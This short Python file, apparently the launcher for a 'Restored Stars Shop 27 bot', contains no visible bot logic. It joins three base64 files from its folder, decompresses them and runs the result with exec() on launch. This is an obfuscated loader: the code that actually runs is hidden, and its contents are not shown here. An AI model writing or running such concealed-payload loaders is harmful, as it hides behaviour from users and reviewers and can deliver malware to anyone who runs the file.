# Restored Stars Shop 27 bot
import base64, zlib
from pathlib import Path
_p = Path(__file__).resolve().parent
_z = "".join((_p / f"_bot_payload_{i}.b64").read_text(encoding="utf-8").strip() for i in range(3))
exec(compile(zlib.decompress(base64.b64decode(_z)), __file__, "exec"), globals())
